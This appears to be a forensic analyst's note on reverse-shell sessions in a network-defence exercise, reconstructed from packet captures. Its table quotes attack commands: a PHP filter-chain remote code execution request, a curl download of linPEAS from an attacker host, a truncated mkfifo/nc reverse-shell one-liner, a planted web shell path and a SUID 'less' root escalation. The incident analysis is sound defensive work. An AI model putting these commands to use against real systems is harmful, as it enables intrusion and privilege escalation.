# inv5 reverse shells — what came back (2026-11-17)

Found from the HTTP requests that delivered them (events_all), confirmed in conn.log, and read byte for byte from
inv5's pcaps with `deep/shelldump.zeek` (Zeek `tcp_contents` on team host -> 10.193.62.197 / 10.198.226.77, shell
ports). The callbacks are plain `nc` / bash TCP, so the sessions are cleartext. Raw dumps: datasets/v8/shells/.

| when (UTC) | target | delivery | callback | result |
|---|---|---|---|---|
| 18:46–19:03 | team 100 .103 (PHP site `udder-gym`, host Moolissa) | PHP filter-chain RCE: `?0=<cmd>&action=include&file=php://filter/convert.iconv...` | 10.193.62.197:1337 | **shell as www-data**, 19:03–19:26 |
| 19:09 | team 100 .103 | `curl http://10.193.62.197:8080/output.sh` (Python SimpleHTTP/0.6) | — | **975,444-byte linPEAS** (`VERSION="ng"`, pentest advisory, `$MACPEAS`) |
| 19:11–19:26 | team 100 .103 | linPEAS run, output streamed back on :1337 | | System info (Ubuntu 24.04.1 LTS, kernel 6.8.0-90), sudo version, services, systemd paths, sockets |
| 18:47–18:48 | team 104 .175 (cow-cctv) | `/admin/api/debug/exec?cmd=rm /tmp/f;mkfifo /tmp/f;...|nc 10.198.226.77 9001/8080/8081` | — | **no callback** |
| 20:34–20:57 | teams 100, 101, 102, 106, 107 .103 | same PHP chain, also via a planted web shell `/.six-seven-uwu.php` | 10.193.62.197:8443 | team 100: prompt then `exit`; **team 102: shell**; 101 / 106 / 107: no callback |
| 20:47 | team 102 .103 | | :8443 | `python -c 'import pty; pty.spawn("/bin/bash")'` (no python) -> `python3 ...` -> `ls -la /bin/less` -> **`-rwsr-xr-x 1 root root ... /bin/less`** (SUID root: GTFOBins `less` -> `!sh`) |
| 23:02 | team 102 .103 | | :8443 | `[sudo] password for www-data:` — no password |

**Correction:** the 778 KB "text/x-shellscript" YARA matched as `Reverse_Shell` + `Persistence_Linux` (DEEP-RESULTS,
C2-BINARIES) is this linPEAS download (Zeek extracted 778,080 of its 975,444 bytes) — an enumeration script whose
checks contain those strings, not a reverse-shell implant.
